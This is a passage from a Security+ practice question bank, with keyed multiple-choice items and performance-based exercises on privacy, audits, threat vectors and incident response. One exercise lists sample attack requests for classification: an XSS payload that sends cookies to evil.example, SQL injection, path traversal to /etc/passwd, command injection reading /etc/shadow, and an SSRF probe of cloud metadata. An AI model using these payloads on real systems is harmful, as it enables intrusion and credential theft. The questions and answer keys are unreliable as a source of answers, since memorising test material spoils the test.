**Explanation:** A data processor handles personal data on behalf of a controller and follows the controller's instructions, as the reminder service does. The clinic is the data controller, because it decides which data is collected and the purposes it is used for.

Video: [Privacy](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/privacy-sy0-701/) (SY0-701 stand-in)

### 231. Objective 5.4: Privacy

A former customer of an online retailer based in the European Union writes to ask that the company erase her account and everything it stores about her. Which privacy right is she exercising?

- A. Right to restrict processing
- B. Right to opt out
- C. Right to be forgotten **(correct)**
- D. Right to data correction

**Explanation:** The right to be forgotten lets a data subject ask an organization to erase the personal data it holds about them, a right that the GDPR provides. Data correction fixes inaccurate personal data, but this customer wants her data removed, not updated.

Video: [Privacy](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/privacy-sy0-701/) (SY0-701 stand-in)

### 232. Objective 5.4: Security Considerations

A former employee sues a company over how a manager handled a complaint. The company's attorneys instruct IT to stop the automatic purge of that manager's email and chat messages, which normally delete after 90 days, until the case ends. What has the company put in place?

- A. A data sovereignty requirement
- B. A legal hold **(correct)**
- C. A data retention schedule
- D. A chain of custody

**Explanation:** A legal hold suspends normal deletion so that information relevant to a lawsuit is preserved until the matter is resolved. The 90-day purge is the company's data retention schedule, and the legal hold overrides it for the affected records.

Video: [Security Considerations](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-considerations-sy0-701/) (SY0-701 stand-in)

### 233. Objective 5.5: Penetration Tests

A company hires a testing firm and gives it the list of internal IP ranges and a standard user account, but no network diagrams, source code, or administrator credentials. Which type of penetration test is this?

- A. A physical penetration test
- B. A known environment test
- C. A partially known environment test **(correct)**
- D. An unknown environment test

**Explanation:** A partially known environment test gives testers some information, such as address ranges and a user-level account, while withholding the rest, which models an attacker with limited inside knowledge. A known environment test would include full details such as diagrams, source code, and administrator access.

Video: [Penetration Tests](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/penetration-tests-sy0-701/) (SY0-701 stand-in)

### 234. Objective 5.5: Penetration Tests

During a two-week exercise, the company's red team attacks production systems while the security operations team watches its monitoring tools. The two teams meet daily to compare which attacks were detected and to tune alerts before the next round. Which testing approach is this?

- A. Offensive
- B. Defensive
- C. Integrated **(correct)**
- D. Physical

**Explanation:** Integrated testing combines offensive and defensive work, so the red team's attacks and the defenders' detections feed each other and improve controls during the exercise. Offensive testing alone covers the red team's attacks without the shared tuning with the defenders that this exercise includes.

Video: [Penetration Tests](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/penetration-tests-sy0-701/) (SY0-701 stand-in)

### 235. Objective 5.5: Penetration Tests

A client asks its penetration testers which of their reconnaissance activities might appear in the client's firewall and intrusion detection logs. Which activity is most likely to be recorded there?

- A. Reviewing old copies of the company website on an archive service
- B. Reading the company's job postings on a recruiting website
- C. Scanning the public servers to fingerprint their operating systems **(correct)**
- D. Reading employee profiles on a professional networking site

**Explanation:** Fingerprinting sends packets directly to the client's systems, which makes it active reconnaissance that firewalls and intrusion detection systems can log. Reading employee profiles, job postings, and archived web pages is passive reconnaissance, which gathers information from third-party sources without touching the client's network.

Video: [Penetration Tests](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/penetration-tests-sy0-701/) (SY0-701 stand-in)

### 236. Objective 5.5: Audits and Assessments

Ahead of its annual external audit, a company has each department manager complete a structured checklist rating how well their team follows the access control standard, then sends the results to the compliance team. Which type of assessment is this?

- A. Penetration test
- B. Self-assessment **(correct)**
- C. Independent third-party audit
- D. Regulatory examination

**Explanation:** A self-assessment is an internal review in which the people responsible for controls evaluate their own compliance, often to find problems before an outside audit. An independent third-party audit is performed by an outside firm with no stake in the results, and here the managers are rating their own teams.

Video: [Audits and Assessments](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/audits-and-assessments-sy0-701/) (SY0-701 stand-in)

### 237. Objective 5.5: Audits and Assessments

A payroll software provider hires an outside audit firm to examine its security controls. At the end, the firm issues a signed written opinion, which the provider shares with clients, stating whether the controls worked as described during the review period. What is this signed opinion?

- A. A gap analysis
- B. An attestation **(correct)**
- C. A self-assessment
- D. A vulnerability scan report

**Explanation:** An attestation is the auditor's formal opinion on whether management's claims about its controls are accurate, and clients rely on it because an independent party signed it. A gap analysis compares current controls with a target framework and lists shortfalls, but it does not certify that existing controls operated as described.

Video: [Audits and Assessments](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/audits-and-assessments-sy0-701/) (SY0-701 stand-in)

### 238. Objective 5.5: Gap Analysis

After acquiring a smaller company, a business compares the acquired firm's account management, access reviews, and logging practices with its own security baseline, rating each area green, yellow, or red to plan the work needed before the networks are joined. Which activity is this?

- A. Penetration testing
- B. Tabletop exercise
- C. Gap analysis **(correct)**
- D. Business impact analysis

**Explanation:** A gap analysis compares the current state with a target, here the parent company's baseline, and shows how much work each area needs to reach it. A business impact analysis measures how disruptions to critical processes would affect the business; it does not compare security practices against a baseline.

Video: [Gap Analysis](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/gap-analysis-sy0-701/) (SY0-701 stand-in)

### 239. Objective 5.6: Security Awareness

An employee clicks a link in an email that appears to come from the company's benefits provider and enters her username and password before noticing that the page address looks wrong. What should she do next?

- A. Change her password and delete the email without telling anyone
- B. Wait to see whether any unusual activity appears in her account this week
- C. Forward the email to coworkers so they know not to click the same link
- D. Report what happened to the security team as soon as possible **(correct)**

**Explanation:** Prompt reporting lets the security team reset the account, end any sessions the attacker opened, check for misuse, and block the link for everyone else. Changing the password and deleting the email without telling anyone leaves the team unaware, so existing attacker sessions and the same email in other inboxes go unaddressed.

Video: [Security Awareness](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-awareness-sy0-701/) (SY0-701 stand-in)

### 240. Objective 5.6: Security Awareness

A company's security awareness program has run for a year, and leadership asks for evidence that it has changed how employees behave. Which measurement best answers that request?

- A. The number of security posters displayed in each office building
- B. The total hours of classroom training the awareness team delivered
- C. The number of training modules published in the learning portal
- D. Phishing simulation click rates and report rates compared over time **(correct)**

**Explanation:** Click and report rates measure what employees do when they meet a realistic lure, so a falling click rate and a rising report rate show that the training is changing behavior. Hours of classroom training delivered measure the program's activity, not whether anyone acts differently afterward.

Video: [Security Awareness](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-awareness-sy0-701/) (SY0-701 stand-in)

### 241. Objective 5.6: User Training

A remote employee's teenage children ask to use her company laptop for homework while she is off duty. The laptop has full disk encryption and endpoint protection. Following common remote work guidance, what should she do?

- A. Allow it as long as she watches what they do
- B. Create a separate local account for the children
- C. Decline and keep the device for her use alone **(correct)**
- D. Allow it while the VPN connection is turned off

**Explanation:** Remote work guidance says family and friends should not use systems that are used for work, because their browsing, downloads, and mistakes can expose company data and accounts. A separate local account still puts the children on a company device that holds company data and connects to company systems.

Video: [User Training](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/user-training-sy0-701/) (SY0-701 stand-in)

### 242. Objective 5.6: User Training

After a trade show, an engineer finds a free USB charging cable in his conference bag from a vendor he does not recognize. He wants to use it to charge his phone from his work laptop. What should he do?

- A. Hand it to the security team without plugging it in **(correct)**
- B. Use it, because a charging cable cannot carry data
- C. Use it after turning off the laptop's wireless connection
- D. Use it after running a full antivirus scan on the laptop

**Explanation:** Cables and removable media from unknown sources can hide electronics that act as a keyboard or deliver malware once connected, so they belong with the security team rather than in a company device. A charging cable can carry data as well as power, and a malicious one can be built to look identical to an ordinary cable.

Video: [User Training](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/user-training-sy0-701/) (SY0-701 stand-in)

### 243. Objective 5.6: Impersonation

An employee gets a call from someone who says he works for the company's IT help desk and needs the six-digit code from her authenticator app to finish fixing her account. The caller ID shows the help desk's number. What should she do?

- A. Ask the caller for his employee ID number and then read the code
- B. Refuse, hang up, and call the help desk back at its published number **(correct)**
- C. Read the code, but refuse to share her password with the caller
- D. Read the code, since the caller ID matches the help desk's number

**Explanation:** Caller ID can be spoofed, and a legitimate help desk does not need a user's one-time code, so she should refuse, verify the request by calling the help desk at its published number, and report the attempt. Trusting the matching caller ID is the mistake the attacker counts on, because the number shown on the screen is easy to fake.

Video: [Impersonation](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/impersonation-sy0-701/) (SY0-701 stand-in)

## Domain 2: Threats, Vulnerabilities & Attacks

### 244. Objective 2.3: Browser Threat Vectors

A user installs a free coupon extension that asks for permission to read and change data on every website. A week later, the user's webmail account sends messages the user never wrote. The password was not changed and MFA is enabled. What most likely gave the attacker access?

- A. The attacker guessed the password and then bypassed MFA by brute force
- B. The extension turned off the browser's certificate warnings
- C. The extension hijacked the signed-in webmail session **(correct)**
- D. The browser's saved form data was sent to the webmail provider

**Explanation:** An extension allowed to read and change data on every site can act inside the signed-in webmail tab or take its session token, so the attacker works within the user's session without the password or the MFA prompt. Guessing the password would still leave MFA in the way, and turning off certificate warnings does not give anyone access to the account.

Video: [Browser Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/browser-threat-vectors-sy0-801/)

### 245. Objective 2.3: Browser Threat Vectors

A web team wants to stop malicious JavaScript injected into its pages from reading users' session cookies. Which cookie attribute should the team set?

- A. Secure
- B. HttpOnly **(correct)**
- C. Max-Age
- D. Domain

**Explanation:** HttpOnly keeps a cookie out of reach of client-side scripts, so injected JavaScript cannot read the session cookie through document.cookie. Secure only makes the browser send the cookie over HTTPS, which does not stop a script running in the page from reading it.

Video: [Browser Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/browser-threat-vectors-sy0-801/)

### 246. Objective 2.3: Network Threat Vectors

Attackers break into a company through the management interface of its internet-facing VPN concentrator, which has not received a firmware update in two years. How should the security team classify the vector the attackers used?

- A. An unpatched network infrastructure device **(correct)**
- B. A message-based phishing campaign
- C. A compromised third-party software update
- D. A malicious removable media device

**Explanation:** Routers, firewalls, and VPN concentrators are network infrastructure devices, and an exposed management interface running outdated firmware is a common way in. Nothing in the scenario involves a message, a vendor's update, or removable media.

Video: [Network Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/network-threat-vectors-sy0-801/)

### 247. Objective 2.3: Network Threat Vectors

An attacker compromises a company's load balancer, which terminates TLS for its web servers, and copies the TLS session keys from the device's memory. What can the attacker do with those keys?

- A. Sign new certificates for the company's domain names
- B. Reset user passwords in the company's directory
- C. Disable the host firewalls on the web servers
- D. Decrypt the traffic of those sessions and read users' data **(correct)**

**Explanation:** Session keys encrypt the traffic of the sessions they belong to, so anyone holding them can decrypt that traffic, which makes TLS-terminating devices valuable targets on the network. Signing certificates needs a CA's private key, and the keys give no control over the directory or the web servers' firewalls.

Video: [Network Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/network-threat-vectors-sy0-801/)

### 248. Objective 2.3: Remote Access Threat Vectors

A scan of a company's public IP addresses finds TCP port 3389 open on an accounting server. Which action best reduces the risk this creates?

- A. Turn on detailed Remote Desktop logging and review the logs weekly
- B. Require users to change their passwords every 30 days
- C. Close the port and allow Remote Desktop only through the company VPN **(correct)**
- D. Move Remote Desktop to a different TCP port above 10000

**Explanation:** Port 3389 is Remote Desktop, and exposing it to the internet invites password attacks and exploits, so the fix is to stop exposing it and reach it only through a VPN. A different port is found by scans within minutes, and password changes or logging do not remove the exposure.

Video: [Remote Access Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/remote-access-threat-vectors-sy0-801/)

### 249. Objective 2.3: Remote Access Threat Vectors

A help desk supports remote users with VNC. A review finds that every VNC server uses the same shared password and that sessions are not encrypted. Which change best addresses both findings?

- A. Tunnel VNC through SSH or a VPN and require individual accounts **(correct)**
- B. Rotate the shared password monthly and limit VNC to business hours
- C. Run VNC on a nonstandard port and hide it from scans
- D. Allow VNC connections only from the help desk's own subnet

**Explanation:** Tunneling VNC through SSH or a VPN encrypts the sessions, and individual accounts remove the shared password and make each session traceable to a person. Rotating the shared password, changing the port, or limiting where connections come from leaves the traffic unencrypted or the password shared.

Video: [Remote Access Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/remote-access-threat-vectors-sy0-801/)

### 250. Objective 2.3: Endpoint Threat Vectors

An EDR alert shows PowerShell running a Base64-encoded command that downloads a script from an unfamiliar domain and runs it in memory. No new executable files were written to disk. Which technique does this describe?

- A. A logic bomb in a scheduled task
- B. Living off the land with built-in tools **(correct)**
- C. A macro virus in an Office attachment
- D. A rootkit in the boot sector

**Explanation:** Living off the land uses tools that already exist on the endpoint, such as PowerShell, so the attack leaves few new files for antivirus to find. A logic bomb, a macro virus, and a boot sector rootkit all depend on malicious code stored on the system, which this alert does not show.

Video: [Endpoint Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/endpoint-threat-vectors-sy0-801/)

### 251. Objective 2.3: Endpoint Threat Vectors

A laptop registered as a trusted device in the company's identity platform is stolen. Sign-ins from trusted devices skip the MFA prompt. What should the security team do first after the theft is reported?

- A. Reimage the laptop as soon as it is recovered
- B. Reset the passwords of every employee in the company right away
- C. Turn off MFA until the investigation is complete
- D. Remove the laptop from the trusted devices and revoke its sessions **(correct)**

**Explanation:** A trusted device is a way in without MFA, so the first step is to remove its trust and end any sessions it holds. Resetting every password is broader than needed, the laptop may never be recovered, and turning off MFA would weaken every other account.

Video: [Endpoint Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/endpoint-threat-vectors-sy0-801/)

## Performance-based questions

14 PBQs written for SY0-801, not copied from SY0-701. The timed exam uses 60 multiple-choice questions and 4 PBQs, the same mix as SY0-701. Where SY0-801 changed a process or its terms (incident response, social engineering, MFA methods, agreement types), the PBQs use the SY0-801 version.

How they were checked: an independent reviewer solved all of them without the answer keys and agreed with every key. Their review led to three changes. The social engineering and MFA PBQs were rebuilt on SY0-801 terms, and the BPA distractor was replaced with SLO. The terminal PBQ was rewritten so the log timeline is consistent, the firewall rule goes ahead of the SSH allow rule, sudo is required, and the attacker's open session is ended and the account locked. All 14 PBQs were opened in the PBQ lab at phone and desktop widths.

### PBQ 1: Choose the certificate feature (match, topic certificates)

A PKI administrator is working through five certificate requests from application teams. Match each request to the certificate type or service that meets it. Not all options will be used.

- One certificate must cover shop.example.com, api.example.com, and any other first-level subdomain of example.com added later: **Wildcard certificate**
- One certificate must cover both example.com and example.net: **Subject alternative name (SAN)**
- Clients should receive the certificate's revocation status from the web server during the TLS handshake: **OCSP stapling**
- A team has generated a key pair and needs a public CA to issue a certificate without the private key leaving its server: **Certificate signing request (CSR)**
- A lab server needs TLS for internal testing only, and no CA should be involved: **Self-signed certificate**

Options: Wildcard certificate, Subject alternative name (SAN), OCSP stapling, Certificate signing request (CSR), Certificate revocation list (CRL), Self-signed certificate, Key escrow.

### PBQ 2: Take the change through approval (order, topic change-management)

A systems team needs to replace the firewall rule set on a production cluster. Put the change management steps in the order the team should complete them.

1. Submit a change request that describes the change and its purpose
2. Complete an impact analysis and write a backout plan
3. Obtain approval from the change advisory board
4. Implement the change during the scheduled maintenance window
5. Verify the result and update the network diagrams and documentation

### PBQ 3: Name the social engineering technique (match, topic phishing)

The security awareness team is classifying five incidents that employees reported this quarter. Match each report to the technique the attacker used. Not all techniques will be used.

- A text message says a parcel is held at customs and links to a page that asks for a card number: **Smishing**
- A caller who says he works on the bank's fraud team asks the employee to read back a one-time code: **Vishing**
- A poster in the break room has a QR code that opens a fake benefits sign-in page: **Quishing**
- An email written for the CFO, naming a pending acquisition, asks her to sign in to a fake board portal: **Whaling**
- A video call shows what looks and sounds like the CEO ordering an urgent transfer, but the CEO never joined the call: **Deepfake**

Options: Smishing, Vishing, Quishing, Whaling, Deepfake, Watering hole attack.

### PBQ 4: Spot the compromised hosts (hotspot, topic indicators-of-compromise)

A SOC analyst is reviewing a summary of overnight activity for five internal hosts. Two of them show indicators of compromise that justify isolating them now.

Select the TWO hosts that show indicators of compromise.

Correct: **HR-PC-07, DEV-PC-12**. Other nodes: Edge firewall, Core switch, FILE-01 (Backup job completed), PRN-02 (Toner low), WEB-01 (CPU 70% at peak hours).

### PBQ 5: Read the attack in the web log (match, topic application-attacks)

A web application firewall flagged five requests in the access log of a customer portal. Match each request to the attack it attempts. Not all attacks will be used.

- GET /search?q=' OR 1=1--: **SQL injection**
- GET /comment?text=<script>fetch('https://evil.example/?c='+document.cookie)</script>: **Cross-site scripting**
- GET /download?file=../../../../etc/passwd: **Directory traversal**
- GET /tools/ping?host=10.0.0.5;cat /etc/shadow: **Command injection**
- GET /preview?url=http://169.254.169.254/latest/meta-data/: **Server-side request forgery**

Options: SQL injection, Cross-site scripting, Directory traversal, Command injection, Server-side request forgery, Replay attack, Cross-site request forgery.

### PBQ 6: Replace the insecure protocols (config, topic secure-protocols)

An audit found cleartext protocols in use across the company. Select the secure protocol the new service policy requires for each use.

Panel: Service Policy · Approved Protocols

- Remote administration of Linux servers: **SSH**
- File transfers to a business partner: **SFTP**
- Directory queries from applications: **LDAPS**
- Network device monitoring: **SNMPv3 with authentication and encryption**
- Email retrieval by mobile clients: **IMAPS**

### PBQ 7: Isolate the plant floor systems (hotspot, topic other-infrastructure-concepts)

A manufacturer's industrial control systems share a flat network with its office systems. The security team is moving the industrial systems to their own isolated segment.

Select the THREE systems that belong on the isolated industrial control segment.

Correct: **PLC, HMI panel, SCADA server**. Other nodes: Edge firewall, Core switch, Finance PC, Mail server, Office printer.

### PBQ 8: Match the recovery requirement (match, topic resiliency)

A continuity planner is choosing recovery options for five requirements from the business impact analysis. Match each requirement to the option that meets it. Not all options will be used.

- Operations must resume within minutes of losing the primary data center: **Hot site**
- The lowest-cost site: space and power only, with equipment brought in after a disaster: **Cold site**
- A restore should need only the last full backup and the single most recent backup taken since it: **Differential backup**
- Each nightly job copies only the data that changed since the previous night's job: **Incremental backup**
- Capture a virtual machine's state immediately before a risky upgrade so it can be rolled back: **Snapshot**

Options: Hot site, Warm site, Cold site, Full backup, Incremental backup, Differential backup, Snapshot.

### PBQ 9: Secure the staff and guest Wi-Fi (config, topic wireless-security-settings)

A branch office's wireless controller still has its installation defaults. Configure it so staff authenticate individually and guests reach only the internet.

Panel: Wireless Controller · Security

- Staff SSID security mode: **WPA3-Enterprise**
- Staff authentication: **802.1X with a RADIUS server**
- Guest network placement: **Separate VLAN with internet-only access**
- Client isolation on the guest SSID: **On (starts off)**
- Wi-Fi Protected Setup (WPS): **Off (starts on)**

### PBQ 10: Contain the brute-force login (terminal, topic log-data)

The SIEM raised an alert for repeated SSH logins against a public web server. You have a shell on the server as a sudo user. Confirm what happened in the authentication log, cut the attacker off, and lock the compromised account.

1. Show the last 20 lines of the authentication log, /var/log/auth.log. Example answer: `tail -n 20 /var/log/auth.log`
2. Count the lines in /var/log/auth.log that mention 198.51.100.23. Example answer: `grep -c 198.51.100.23 /var/log/auth.log`
3. Block new connections from 198.51.100.23 with ufw, placing the rule ahead of the existing rule that allows SSH. Example answer: `sudo ufw insert 1 deny from 198.51.100.23`
4. Blocking new connections does not end the session that is already open. End it by stopping sshd process 4410. Example answer: `sudo kill 4410`
5. Lock the admin account so the guessed password can no longer be used. Example answer: `sudo passwd -l admin`

### PBQ 11: Handle the laptop evidence in order (order, topic digital-forensics)

Investigators are seizing a powered-on laptop that was used in an insider data theft. Put the steps in the order that preserves the evidence and keeps it admissible.

1. Photograph the scene and record what is on the screen
2. Capture the contents of memory
3. Create a bit-for-bit image of the drive through a write blocker
4. Hash the image and record it on the chain of custody form
5. Analyze a verified copy of the image
6. Write the report of findings

### PBQ 12: Classify the MFA methods (match, topic multifactor-authentication)

An identity team is documenting the second factors its sign-in service accepts. Match each method to its type.

- A FIDO2 security key that plugs into the laptop's USB port: **Hard token**
- An authenticator app installed on the user's phone: **Soft token**
- A fingerprint reader built into the laptop: **Biometrics**
- A single-use code sent to the user's phone number by text message: **One-time password (OTP) by SMS**
- One of ten printed codes issued for use when the user's phone is lost: **Backup code**

Options: Hard token, Soft token, Biometrics, One-time password (OTP) by SMS, Backup code.

### PBQ 13: Choose the agreement (match, topic agreement-types)

A vendor manager is assembling the paperwork for several partner relationships. Match each need to the agreement that covers it. Not all agreements will be used.

- A contract term stating the uptime a hosting provider guarantees and the service credits owed if it falls short: **SLA**
- Defines the deliverables, schedule, and cost of one penetration test: **SOW**
- Stops a consultant from disclosing what they learn during an assessment: **NDA**
- Sets the general legal terms for all future projects between a company and a vendor: **MSA**
- Records two agencies' shared intent to cooperate, without binding obligations: **MOU**

Options: SLA, MOU, MSA, SOW, NDA, SLO, MOA.

### PBQ 14: Pick the risk response (match, topic risk-management-strategies)

A risk committee is recording its decision for four entries in the risk register. Match each decision to the risk response strategy it represents.

- Buy cyber insurance to cover the cost of recovering from ransomware: **Transfer**
- Retire a legacy file-sharing service that cannot be secured: **Avoid**
- Deploy EDR on every endpoint to reduce the chance of malware spreading: **Mitigate**
- Document a low-impact risk and have the risk owner sign off without further action: **Accept**

Options: Transfer, Accept, Avoid, Mitigate.
